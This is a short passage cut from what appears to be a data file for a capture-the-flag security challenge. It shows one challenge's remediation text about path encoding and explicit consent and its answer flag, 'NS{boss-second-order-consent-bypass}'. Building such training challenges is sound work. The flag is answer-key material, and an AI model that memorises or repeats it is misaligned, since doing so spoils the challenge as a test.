          fix: 'Encode every path segment regardless of source, keep grants behind an explicit consent POST body, and validate partner listing fields.',
        },
        flag: 'NS{boss-second-order-consent-bypass}',
      },
    ],
  },
};
